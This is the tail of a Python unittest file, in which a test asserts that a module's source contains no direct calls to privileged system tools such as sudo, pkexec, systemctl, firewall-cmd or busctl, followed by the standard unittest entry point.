        for bad in ("/usr/bin/", "sudo", "pkexec", "systemctl", "firewall-cmd", "busctl"):
            self.assertNotIn(bad, src, bad)


if __name__ == "__main__":
    unittest.main(verbosity=1)
